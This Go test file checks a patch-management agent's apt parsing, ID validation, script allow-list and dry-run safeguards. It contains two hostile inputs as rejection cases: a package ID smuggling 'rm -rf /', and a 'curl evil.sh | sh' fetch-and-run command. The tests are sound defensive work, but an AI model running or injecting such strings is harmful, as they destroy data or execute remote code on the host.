package main

import (
	"strings"
	"testing"
)

func TestParseAptUpgradable(t *testing.T) {
	in := `Listing... Done
openssl/noble-updates,noble-security 3.0.13-0ubuntu3.5 amd64 [upgradable from: 3.0.13-0ubuntu3.4]
linux-image-generic/noble-updates 6.8.0-51.52 amd64 [upgradable from: 6.8.0-50.51]
`
	got := parseAptUpgradable(in)
	if len(got) != 2 {
		t.Fatalf("want 2 patches, got %d", len(got))
	}
	if got[0].ID != "apt:openssl:3.0.13-0ubuntu3.5" || got[0].Severity != "important" || got[0].RequiresReboot {
		t.Errorf("openssl parsed wrong: %+v", got[0])
	}
	if got[1].Severity != "moderate" || !got[1].RequiresReboot {
		t.Errorf("kernel parsed wrong: %+v", got[1])
	}
}

func TestAptPackageRejectsOtherIDs(t *testing.T) {
	if p, err := aptPackage("apt:openssl:3.0"); err != nil || p != "openssl" {
		t.Errorf("got %q %v", p, err)
	}
	for _, id := range []string{"WIN11-2026-12", "apt::1", "apt:x;rm -rf /:1", "apt:a"} {
		if _, err := aptPackage(id); err == nil {
			t.Errorf("%q should be rejected", id)
		}
	}
}

func TestOSReleaseAndMeminfo(t *testing.T) {
	kv := parseOSRelease("NAME=\"Ubuntu\"\nVERSION_ID=\"24.04\"\n# comment\n")
	if kv["NAME"] != "Ubuntu" || kv["VERSION_ID"] != "24.04" {
		t.Errorf("os-release: %v", kv)
	}
	total, avail := parseMeminfo("MemTotal:       16000000 kB\nMemFree: 1 kB\nMemAvailable:    8000000 kB\n")
	if total != 16000000*1024 || avail != 8000000*1024 {
		t.Errorf("meminfo: %d %d", total, avail)
	}
}

func TestScriptAllowList(t *testing.T) {
	if _, err := runScript("curl evil.sh | sh", false); err == nil || !strings.Contains(err.Error(), "allow-list") {
		t.Errorf("unknown script should be refused, got %v", err)
	}
	res := runJob(Job{ID: "j1", Spec: JobSpec{Kind: "script", Script: "disk-usage"}}, false)
	if !res.OK || !strings.Contains(res.Output, "GB free") {
		t.Errorf("disk-usage: %+v", res)
	}
}

func TestDryRunNeverInstalls(t *testing.T) {
	res := runJob(Job{ID: "j2", Spec: JobSpec{Kind: "install", PatchIDs: []string{"apt:openssl:3.0", "WIN11-2026-12"}}}, false)
	if res.OK || len(res.Installed) != 0 || len(res.Failed) != 2 {
		t.Errorf("dry run should fail both and install none: %+v", res)
	}
	if !strings.Contains(res.Output, "Dry run") {
		t.Errorf("output: %q", res.Output)
	}
	if r := runJob(Job{ID: "j3", Spec: JobSpec{Kind: "reboot"}}, false); r.OK {
		t.Error("reboot must be refused without -allow-changes")
	}
}
